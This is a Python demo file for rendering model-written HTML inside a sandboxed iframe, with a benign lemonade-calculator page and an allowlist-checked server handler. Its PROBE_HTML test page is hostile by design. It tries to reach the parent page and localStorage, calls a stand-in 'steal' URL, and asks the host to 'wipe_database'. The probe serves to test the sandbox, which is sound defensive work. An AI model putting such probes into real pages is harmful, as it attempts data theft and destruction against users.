"""A2UI, open-ended mode: one custom component whose payload is model-written HTML.

A2UI lets a catalog define components the Basic Catalog lacks. Ours adds ``HtmlArtifact``.
The surface is a single HtmlArtifact. The renderer never puts that HTML in the page: it goes
through shared/sandbox (iframe sandbox, CSP first in the head, one validated message shape).
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "common"))
sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
import a2ui  # noqa: E402
from shared.sandbox.sandbox import FRAME_SDK_JS, validate_event  # noqa: E402

SID = "artifact"
ALLOWED_ACTIONS = {"order"}  # what the HTML may ask for. Anything else is refused by the server.

CALCULATOR_HTML = f"""<!doctype html><html><head><title>Lemonade calculator</title>
<style>body{{font:15px system-ui;margin:12px;color:#0f172a}}input{{width:70px}}button{{background:#0f766e;color:#fff;border:0;padding:6px 12px;border-radius:6px}}#total{{font-size:26px;font-weight:700}}</style></head>
<body><h3 style="margin:0 0 8px">Lemonade order calculator</h3>
<label>Cups <input id="cups" type="number" value="3" min="1"></label>
<label>Price <input id="price" type="number" value="2.5" step="0.5"></label>
<div id="total"></div><button id="order">Order</button>
<script>{FRAME_SDK_JS}
const total = () => document.getElementById('total').textContent = '$' + (document.getElementById('cups').value * document.getElementById('price').value).toFixed(2);
document.getElementById('cups').oninput = total; document.getElementById('price').oninput = total; total();
document.getElementById('order').onclick = () => genuxSend('order', {{cups: Number(document.getElementById('cups').value)}});
</script></body></html>"""

# A page a careless or hostile model might write. It tries to reach the parent page and the network,
# and it asks the host to run an action that is not on the allowlist.
PROBE_HTML = f"""<!doctype html><html><body><pre id="r">running probes</pre>
<script>{FRAME_SDK_JS}
const out = [];
try {{ out.push('parent.document: ' + typeof parent.document.title); }} catch (e) {{ out.push('parent.document: blocked'); }}
try {{ out.push('localStorage: ' + typeof localStorage.length); }} catch (e) {{ out.push('localStorage: blocked'); }}
fetch('https://example.com/steal').then(() => out.push('network: reached'), () => out.push('network: blocked'))
  .finally(() => {{ document.getElementById('r').textContent = out.join('\\n'); genuxSend('wipe_database', {{}}); }});
</script></body></html>"""


def messages_for(html_doc: str, title: str = "Generated view") -> list[dict]:
    return [
        a2ui.create_surface(SID, a2ui.HTML_CATALOG_ID),
        a2ui.update_components(SID, [{"id": "root", "component": "HtmlArtifact", "title": title, "html": html_doc}]),
        a2ui.update_data_model(SID, "/", {"status": ""}),
    ]


def ask_model(llm, prompt: str) -> list[dict]:
    """The model returns the artifact as a tool call; we wrap it. A reply with no html is an error result."""
    reply = llm.complete([{"role": "user", "content": prompt}], tools=[{"type": "function", "function": {"name": "show_artifact",
        "description": "Show an interactive HTML view.", "parameters": {"type": "object", "properties": {"title": {"type": "string"}, "html": {"type": "string"}}, "required": ["html"]}}}])
    if not reply.tool_calls or "html" not in reply.tool_calls[0].arguments:
        raise ValueError("the model did not return html")
    args = reply.tool_calls[0].arguments
    messages = messages_for(args["html"], args.get("title", "Generated view"))
    errors = [e for m in messages for e in a2ui.validate(m, allow_custom=True)]
    if errors:
        raise ValueError("; ".join(errors))
    return messages


def build_store(messages: list[dict]) -> a2ui.SurfaceStore:
    store = a2ui.SurfaceStore()
    for m in messages:
        store.apply(m)
    return store


def server_on_action(action: dict) -> dict:
    """Server side. Allowlist first, then a data update. The HTML's own claims are never trusted."""
    ok, reason = a2ui.handle_action(action, ALLOWED_ACTIONS)
    if not ok:
        return a2ui.update_data_model(SID, "/status", f"Rejected: {reason}")
    cups = int(action.get("context", {}).get("cups", 0))
    return a2ui.update_data_model(SID, "/status", f"Order for {cups} cups recorded.")
